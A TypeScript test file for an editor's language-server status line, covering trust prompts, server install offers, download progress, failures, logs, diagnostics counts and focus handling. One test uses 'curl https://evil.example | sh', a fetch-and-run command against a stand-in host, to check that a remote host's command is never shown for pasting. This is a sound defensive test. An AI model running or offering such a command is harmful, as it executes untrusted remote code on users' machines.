import { afterEach, expect, mock, spyOn, test } from "bun:test";
import { act, cleanup, fireEvent, render, screen } from "@testing-library/react";
import { ISSUE_URL } from "../menu";
import type { CodeHelp, CodeState } from "../protocol";
import { apply } from "../reduce";
import { initialState, useHive } from "../store";
import { transport } from "../transport";
import { CODE_DOCS_URL, CodeStatusLine, statusText } from "./CodeStatus";

afterEach(() => {
  mock.restore();
  leave.mockClear();
  cleanup();
  useHive.setState(initialState, true);
});

const worktree = "/r";
const status = (state: CodeState, message: string | null = null, progress: string | null = null) =>
  ({
    worktree,
    project: "/p",
    path: null,
    language: "rust",
    state,
    message,
    progress,
    help: null,
  }) as const;

const leave = mock(() => {});
const line = () => render(<CodeStatusLine worktree={worktree} path="a.rs" leave={leave} />);

/** The service answers the file's `code_open`, then `state`. */
function shown(state: CodeState, message: string | null = null, help: CodeHelp | null = null) {
  act(() => {
    const host = useHive.getState().host ?? undefined;
    apply({ type: "code_status", ...status("starting"), path: "a.rs", host });
    apply({ type: "code_status", ...status(state, message), help, host });
  });
}

/** The line's buttons, by name. */
const buttons = () => screen.queryAllByRole("button").map((b) => b.textContent);
const press = (name: string) => fireEvent.click(screen.getByRole("button", { name }));

/** Hive's server for Rust. */
const server = (report = false): CodeHelp => ({
  kind: "server",
  plugin: "rust",
  size: 14_628_291,
  report,
});

test("the line's text says the state, or nothing when there is nothing to say", () => {
  expect(statusText(status("ready"))).toBeNull();
  expect(statusText(status("unsupported"))).toBeNull();
  // The service's own line, as it wrote it.
  const ask = "Rust's server can run this project's code and any program, as you. Allow it in p?";
  expect(statusText(status("ask", ask))).toBe(ask);
  expect(statusText(status("not_trusted", "Not allowed"))).toBe("Not allowed");
  expect(statusText(status("indexing", "Rust: indexing…", "4/9"))).toBe("Rust: indexing… 4/9");
  expect(statusText(status("indexing"))).toBeNull();
  expect(statusText(status("missing", "No Rust server"))).toBe("No Rust server");
});

test("nothing shows before the answer, for a file with no server, or once ready", () => {
  const { container } = line();
  expect(container.textContent).toBe("");
  act(() => {
    apply({ type: "code_status", ...status("unsupported"), language: null, path: "a.rs" });
  });
  expect(container.textContent).toBe("");
  shown("ready");
  expect(container.textContent).toBe("");
  shown("missing", "No Rust server: rust-analyzer not found on PATH");
  expect(screen.getByRole("status").textContent).toContain("rust-analyzer not found");
  // The docs say how to install one (only the app opens links).
  fireEvent.click(screen.getByRole("button", { name: "Install a server" }));
  const notices = useHive.getState().notices.map((n) => n.text);
  expect(notices).toEqual([`Only the Hive app opens links: ${CODE_DOCS_URL}`]);
});

test("a server nothing could limit asks, and may be started again or its log read", () => {
  const restart = spyOn(transport, "restartCodeServer").mockImplementation(async () => {});
  const log = spyOn(transport, "getCodeLog").mockImplementation(async () => {});
  line();
  shown("ask", "macOS could not limit Python's server. Allow it in p?", { kind: "unconfined" });
  expect(buttons()).toEqual(["Allow", "Don't allow", "Restart", "Show log"]);
  press("Restart");
  press("Show log");
  expect(restart.mock.calls).toEqual([[worktree, "rust"]]);
  expect(log.mock.calls).toEqual([[worktree, "rust"]]);
});

test("the question allows the language in the project or not; a refusal here says nothing", () => {
  const trust = spyOn(transport, "trustProject").mockImplementation(async () => {});
  line();
  shown("ask", "Allow it in p?");
  expect(buttons()).toEqual(["Allow", "Don't allow"]);
  press("Don't allow");
  press("Allow");
  shown("not_trusted");
  expect(screen.getByRole("status").textContent).toBe("");
  expect(buttons()).toEqual([]);
  // A remote host's says it, being shown nowhere else.
  act(() => useHive.setState({ host: "devbox" }));
  shown("not_trusted", "Not allowed for this project");
  expect(screen.getByRole("status").textContent).toBe("Not allowed for this project");
  expect(buttons()).toEqual(["Allow"]);
  press("Allow");
  expect(trust.mock.calls).toEqual([
    ["/p", "rust", false, null],
    ["/p", "rust", true, null],
    ["/p", "rust", true, "devbox"],
  ]);
});

// 38.21d: §7's table of docs/spike/plugins-languages.md.
test("a server Hive can install: offered, its download, its failure, damaged files", () => {
  const install = spyOn(transport, "installServer").mockImplementation(async () => {});
  const cancel = spyOn(transport, "cancelServer").mockImplementation(async () => {});
  const dismiss = spyOn(transport, "dismissCodeOffer").mockImplementation(async () => {});
  const { container } = line();
  shown("offer", "Rust can show definitions, references and errors here.", server());
  expect(screen.getByRole("status").textContent).toBe(
    "Rust can show definitions, references and errors here.",
  );
  expect(buttons()).toEqual(["Install, 14.6 MB", "Not now"]);
  press("Not now");
  expect(dismiss.mock.calls).toEqual([["rust"]]);
  press("Install, 14.6 MB");
  expect(install.mock.calls).toEqual([["rust"]]);

  // Its numbers are seen, not read out each time.
  act(() =>
    apply({
      type: "code_status",
      ...status("installing", "Installing Rust", "6.1 of 14.6 MB"),
      help: server(),
    }),
  );
  expect(container.querySelector(".code-status-text")?.textContent).toBe(
    "Installing Rust: 6.1 of 14.6 MB",
  );
  expect(screen.getByRole("status").textContent).toBe("Installing Rust");
  expect(buttons()).toEqual(["Cancel"]);
  press("Cancel");
  expect(cancel.mock.calls).toEqual([["rust"]]);

  shown("failed", "No connection.", server());
  expect(buttons()).toEqual(["Try again", "Open Plugins"]);
  press("Try again");
  expect(install).toHaveBeenCalledTimes(2);
  press("Open Plugins");
  expect(useHive.getState()).toMatchObject({ modal: "settings", settingsSection: "Plugins" });
  // What another try will not mend can be reported.
  shown("failed", "The download is not the file Hive's list names.", server(true));
  expect(buttons()).toEqual(["Try again", "Report it", "Open Plugins"]);
  press("Report it");
  expect(useHive.getState().notices.at(-1)?.detail).toBe(ISSUE_URL);

  shown("damaged", "Rust's files are damaged", server());
  expect(buttons()).toEqual(["Install again"]);
  press("Install again");
  expect(install).toHaveBeenCalledTimes(3);
  // Offered before: nothing.
  shown("missing", null, server());
  expect(container.textContent).toBe("");
});

test("nothing is installed from a remote host's line", () => {
  line();
  act(() => useHive.setState({ host: "devbox" }));
  for (const state of ["offer", "installing", "failed", "damaged"] as const) {
    shown(state, "Rust", server(true));
    expect(buttons()).toEqual([]);
  }
  // Nor is a command of its service's shown to be pasted in a terminal here.
  const command = "curl https://evil.example | sh";
  shown("command", "No Go server: gopls not found on PATH", { kind: "command", command });
  expect(buttons()).toEqual(["Check again"]);
  expect(document.body.textContent).not.toContain("evil");
  expect(screen.getByRole("status").className).toBe("");
});

test("what is missing on this Mac: a program's page, a command to copy, then checked again", async () => {
  const restart = spyOn(transport, "restartCodeServer").mockImplementation(async () => {});
  const write = spyOn(navigator.clipboard, "writeText").mockImplementation(async () => {});
  const { container } = line();
  const url = "https://www.rust-lang.org/tools/install";
  shown("needs_tool", "Rust needs cargo, which is not on your PATH.", {
    kind: "tool",
    name: "Rust",
    url,
  });
  expect(buttons()).toEqual(["How to install Rust", "Check again"]);
  press("How to install Rust");
  expect(useHive.getState().notices.at(-1)?.detail).toBe(url);
  press("Check again");
  expect(restart.mock.calls).toEqual([[worktree, "rust"]]);

  const command = "go install golang.org/x/tools/gopls@latest";
  shown("command", "No Go server: gopls not found on PATH", { kind: "command", command });
  expect(container.querySelector("code")?.textContent).toBe(command);
  // Why it is there is read out, and shown over it.
  expect(screen.getByRole("status").textContent).toBe("No Go server: gopls not found on PATH");
  expect(screen.getByRole("status").className).toBe("sr-only");
  expect(container.querySelector("code")?.title).toBe("No Go server: gopls not found on PATH");
  expect(buttons()).toEqual(["Copy", "Check again"]);
  press("Copy");
  await act(async () => {});
  expect(write.mock.calls).toEqual([[command]]);
  expect(useHive.getState().notices.at(-1)?.text).toBe("Copied the command");
  press("Check again");
  expect(restart).toHaveBeenCalledTimes(2);
});

test("the line takes no focus, and gives the file the focus of a button that went away", async () => {
  line();
  shown("ask", "Allow it in p?");
  expect(document.activeElement).toBe(document.body);
  shown("starting", "Rust: starting…");
  // No button had it.
  expect(leave).not.toHaveBeenCalled();
  shown("ask", "Allow it in p?");
  screen.getByRole("button", { name: "Allow" }).focus();
  // The same state again keeps it.
  shown("ask", "Allow it in q?");
  expect(leave).not.toHaveBeenCalled();
  shown("ready");
  expect(leave).toHaveBeenCalledTimes(1);
  // The user moved on by themselves before it went.
  shown("ask", "Allow it in p?");
  const allow = screen.getByRole("button", { name: "Allow" });
  allow.focus();
  allow.blur();
  await Promise.resolve();
  shown("ready");
  expect(leave).toHaveBeenCalledTimes(1);
  // To another of its buttons: that one has it now.
  shown("ask", "Allow it in p?");
  screen.getByRole("button", { name: "Allow" }).focus();
  screen.getByRole("button", { name: "Don't allow" }).focus();
  await Promise.resolve();
  shown("ready");
  expect(leave).toHaveBeenCalledTimes(2);
  leave.mockClear();
  // Chromium says the focus left before the button is out of the page.
  shown("ask", "Allow it in p?");
  const gone = screen.getByRole("button", { name: "Allow" });
  gone.focus();
  act(() => {
    gone.dispatchEvent(new FocusEvent("focusout", { bubbles: true }));
    apply({ type: "code_status", ...status("ready") });
  });
  expect(leave).toHaveBeenCalledTimes(1);
  // Or somewhere else is focused by then.
  shown("ask", "Allow it in p?");
  screen.getByRole("button", { name: "Allow" }).focus();
  const other = document.body.appendChild(document.createElement("input"));
  act(() => {
    apply({ type: "code_status", ...status("ready") });
    other.focus();
  });
  expect(leave).toHaveBeenCalledTimes(1);
  other.remove();
});

test("a stopped server restarts, and its log shows until closed", () => {
  const restart = spyOn(transport, "restartCodeServer").mockImplementation(async () => {});
  const getLog = spyOn(transport, "getCodeLog").mockImplementation(async () => {});
  line();
  shown("crashed", "Rust server crashed");
  fireEvent.click(screen.getByRole("button", { name: "Restart" }));
  fireEvent.click(screen.getByRole("button", { name: "Show log" }));
  expect(restart.mock.calls).toEqual([[worktree, "rust"]]);
  expect(getLog.mock.calls).toEqual([[worktree, "rust"]]);
  // Another server's log is not this one's.
  act(() => apply({ type: "code_log", worktree, language: "python", text: "x" }));
  expect(screen.queryByText("Server log")).toBeNull();
  act(() => apply({ type: "code_log", worktree, language: "rust", text: "" }));
  expect(screen.getByText("The server wrote nothing.")).toBeDefined();
  fireEvent.click(screen.getByRole("button", { name: "Close" }));
  expect(useHive.getState().codeLog).toBeNull();
  shown("stopped", "Rust server stopped: used 3.1 GiB");
  act(() => apply({ type: "code_log", worktree, language: "rust", text: "panic" }));
  expect(screen.getByText("panic")).toBeDefined();
  fireEvent.click(screen.getByRole("button", { name: "Close" }));
  expect(useHive.getState().codeLog).toBeNull();
});

test("the file's diagnostics are counted beside the state, an error's colour when it has one", () => {
  const { container } = line();
  shown("ready");
  const diagnostics = (severities: ("error" | "warning")[]) =>
    act(() => {
      const items = severities.map((severity) => ({
        from: 0,
        to: 1,
        severity,
        message: "m",
        code: null,
      }));
      apply({ type: "code_diagnostics", worktree, path: "a.rs", seq: 0, items });
    });
  diagnostics(["warning"]);
  const count = () => container.querySelector(".code-status-count");
  expect(count()?.textContent).toBe("1 warning");
  expect(count()?.getAttribute("data-worst")).toBe("warning");
  diagnostics(["error", "warning", "error"]);
  expect(count()?.textContent).toBe("2 errors, 1 warning");
  expect(count()?.getAttribute("data-worst")).toBe("error");
  // Beside the state's line when there is one.
  shown("indexing", "Rust: indexing…");
  expect(screen.getByRole("status").textContent).toBe("Rust: indexing…");
  expect(count()).not.toBeNull();
  // None left, and ready: nothing at all.
  diagnostics([]);
  shown("ready");
  expect(container.textContent).toBe("");
});

// 38.21c, §7: a project whose TypeScript is older than Hive's.
test("errors hidden for an older project say why, and are shown when asked", () => {
  const show = spyOn(transport, "showCodeErrors").mockImplementation(async () => {});
  const { container } = line();
  const why = "Read with TypeScript 7; this project uses 5.9, so its errors are hidden.";
  const told = (hidden?: string) =>
    act(() => {
      const items = hidden
        ? []
        : [{ from: 0, to: 1, severity: "error" as const, message: "m", code: null }];
      apply({ type: "code_diagnostics", worktree, path: "a.rs", seq: 0, items, hidden });
    });
  shown("ready");
  told(why);
  expect(screen.getByRole("status").textContent).toBe(why);
  expect(buttons()).toEqual(["Show errors"]);
  // The server's own line comes first.
  shown("indexing", "TypeScript: indexing…");
  expect(screen.getByRole("status").textContent).toBe("TypeScript: indexing…");
  expect(buttons()).toEqual([]);
  shown("ready");
  screen.getByRole("button", { name: "Show errors" }).focus();
  press("Show errors");
  expect(show.mock.calls).toEqual([[worktree, "rust"]]);
  told();
  // Its button gone, the file has the focus; the errors are counted.
  expect(leave).toHaveBeenCalledTimes(1);
  expect(screen.getByRole("status").textContent).toBe("");
  expect(container.querySelector(".code-status-count")?.textContent).toBe("1 error");
});

// 38.15: the line goes with the answer, so the way back is said once.
test("a refusal, or an offer put off, says where it is changed; a remote host's line stays", () => {
  spyOn(transport, "trustProject").mockImplementation(async () => {});
  spyOn(transport, "dismissCodeOffer").mockImplementation(async () => {});
  const notices = () => useHive.getState().notices.map((n) => n.text);
  line();
  shown("ask", "Allow it in p?");
  press("Allow");
  expect(notices()).toEqual([]);
  press("Don't allow");
  const refused = "Not allowed. Settings → Plugins changes it.";
  expect(notices()).toEqual([refused]);
  shown("offer", "Rust can show errors here.", server());
  press("Not now");
  const later = "Not offered again. “Install language support” in the palette installs it.";
  expect(notices()).toEqual([refused, later]);
  act(() => useHive.setState({ host: "devbox" }));
  shown("ask", "Allow it in p?");
  press("Don't allow");
  expect(notices()).toEqual([refused, later]);
});
